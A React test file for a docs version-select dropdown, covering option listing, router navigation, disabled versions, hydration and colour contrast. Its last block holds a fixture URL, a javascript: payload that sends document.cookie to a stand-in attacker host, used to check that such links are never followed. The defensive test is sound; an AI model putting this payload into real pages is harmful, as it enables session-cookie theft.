import { act, render, screen, within } from '@testing-library/react';
import userEvent from '@testing-library/user-event';
import { hydrateRoot } from 'react-dom/client';
import { renderToString } from 'react-dom/server';
import { afterEach, describe, expect, it, vi } from 'vitest';

import { iconsBelow, outlinesBelow, textBelow, themeColourClasses } from '../../lib/docs/colour-check';
import { DocsRouterProvider } from './docs-router';
import { VersionSelect } from './version-select';
import type { DocsVersion } from './version-select';

const versions: DocsVersion[] = [
    { id: '1.x', label: '1.x', latest: true, url: '/docs/1.x/gates' },
    { id: '0.x', label: '0.x', latest: false, url: '/docs/0.x/gates' },
    { id: '0.1', label: '0.1', latest: false, url: null },
];

/** Draws the select on version 0.x, with a router whose navigate is the returned mock. */
function draw() {
    const navigate = vi.fn();

    render(
        <DocsRouterProvider navigate={navigate}>
            <VersionSelect version="0.x" versions={versions} />
        </DocsRouterProvider>,
    );

    return { navigate, user: userEvent.setup() };
}

afterEach(() => {
    vi.unstubAllGlobals();
    vi.restoreAllMocks();
});

const combobox = () => screen.getByRole('combobox', { name: 'Docs version' });

describe('VersionSelect', () => {
    it('shows the version being read', () => {
        draw();

        expect(screen.getByRole('combobox', { name: 'Docs version' })).toHaveTextContent('Version 0.x');
    });

    it('lists each version, and marks the latest', async () => {
        const { user } = draw();

        await user.click(screen.getByRole('combobox', { name: 'Docs version' }));

        // A screen reader hears "Version 1.x, latest", with a separator.
        expect(screen.getAllByRole('option').map((option) => option.textContent)).toEqual([
            'Version 1.x, latest',
            'Version 0.x',
            'Version 0.1',
        ]);
    });

    it("goes to a version's URL through the router when the reader picks it", async () => {
        const { navigate, user } = draw();

        await user.click(screen.getByRole('combobox', { name: 'Docs version' }));
        await user.click(screen.getByRole('option', { name: /Version 1\.x/ }));

        expect(navigate.mock.calls).toEqual([['/docs/1.x/gates']]);
    });

    it('stays on the page for a version with nowhere to go', async () => {
        const { navigate, user } = draw();

        await user.click(screen.getByRole('combobox', { name: 'Docs version' }));
        await user.click(screen.getByRole('option', { name: 'Version 0.1' }));

        expect(navigate).not.toHaveBeenCalled();
    });
});

describe('a version with nowhere to go', () => {
    it('is listed but cannot be picked', async () => {
        const { user } = draw();

        await user.click(combobox());

        expect(screen.getByRole('option', { name: 'Version 0.1' })).toHaveAttribute('aria-disabled', 'true');
        expect(screen.getByRole('option', { name: /Version 1\.x/ })).not.toHaveAttribute('aria-disabled', 'true');
    });
});

describe('the version being read', () => {
    it('shows a version the list does not hold by its id', () => {
        render(<VersionSelect version="0.9" versions={versions} />);

        expect(combobox()).toHaveTextContent('Version 0.9');
    });

    it('renders on the server with the version shown, and hydrates without a mismatch', async () => {
        const host = document.createElement('div');
        const errors = vi.spyOn(console, 'error').mockImplementation(() => {});
        const recoverable = vi.fn();
        const select = <VersionSelect version="0.x" versions={versions} />;

        host.innerHTML = renderToString(select);
        document.body.append(host);

        try {
            expect(within(host).getByRole('combobox')).toHaveTextContent('Version 0.x');

            const root = await act(async () => hydrateRoot(host, select, { onRecoverableError: recoverable }));

            expect(within(host).getByRole('combobox')).toHaveTextContent('Version 0.x');
            expect(recoverable).not.toHaveBeenCalled();
            expect(errors).not.toHaveBeenCalled();

            act(() => root.unmount());
        } finally {
            host.remove();
        }
    });
});

describe('the colours', () => {
    /** Draws the select and opens its list, with the version being read highlighted. */
    async function opened() {
        const { user } = draw();
        const trigger = combobox().parentElement!;
        const closed = { theme: themeColourClasses(trigger), below: [...textBelow(trigger), ...iconsBelow(trigger), ...outlinesBelow(trigger)] };

        await user.click(combobox());

        const list = screen.getByRole('listbox');

        expect(within(list).getByRole('option', { name: 'Version 0.x' })).toHaveAttribute('data-highlighted');

        // The list's own box: Radix puts the listbox inside the content it paints.
        return { closed, list: list.closest('[data-radix-popper-content-wrapper]') ?? list };
    }

    it('draws the button and the list in the docs colours, which .dark leaves light', async () => {
        const { closed, list } = await opened();

        expect(closed.theme).toEqual([]);
        expect(themeColourClasses(list)).toEqual([]);
    });

    it('keeps text at 4.5:1, icons at 3:1, and one solid accent outline on what has focus or is highlighted', async () => {
        const { closed, list } = await opened();

        expect(closed.below).toEqual([]);
        expect([...textBelow(list), ...iconsBelow(list), ...outlinesBelow(list)]).toEqual([]);
    });
});

describe('a version whose URL is not a web page', () => {
    const hostile: DocsVersion[] = [
        { id: '1.x', label: '1.x', latest: true, url: "javascript:fetch('//evil.example/?'+document.cookie)" },
        { id: '0.x', label: '0.x', latest: false, url: '/docs/0.x/gates' },
    ];

    it("goes nowhere through the host's router", async () => {
        const navigate = vi.fn();
        const user = userEvent.setup();

        render(
            <DocsRouterProvider navigate={navigate}>
                <VersionSelect version="0.x" versions={hostile} />
            </DocsRouterProvider>,
        );
        await user.click(combobox());
        await user.click(screen.getByRole('option', { name: /Version 1\.x/ }));

        expect(navigate).not.toHaveBeenCalled();
    });

    it('goes nowhere without a router, where navigating loads the page', async () => {
        const assign = vi.fn();
        const user = userEvent.setup();

        vi.stubGlobal('location', { href: 'https://docs.example.com/docs/0.x/gates', assign });
        render(<VersionSelect version="0.x" versions={hostile} />);
        await user.click(combobox());
        await user.click(screen.getByRole('option', { name: /Version 1\.x/ }));

        expect(assign).not.toHaveBeenCalled();
    });
});
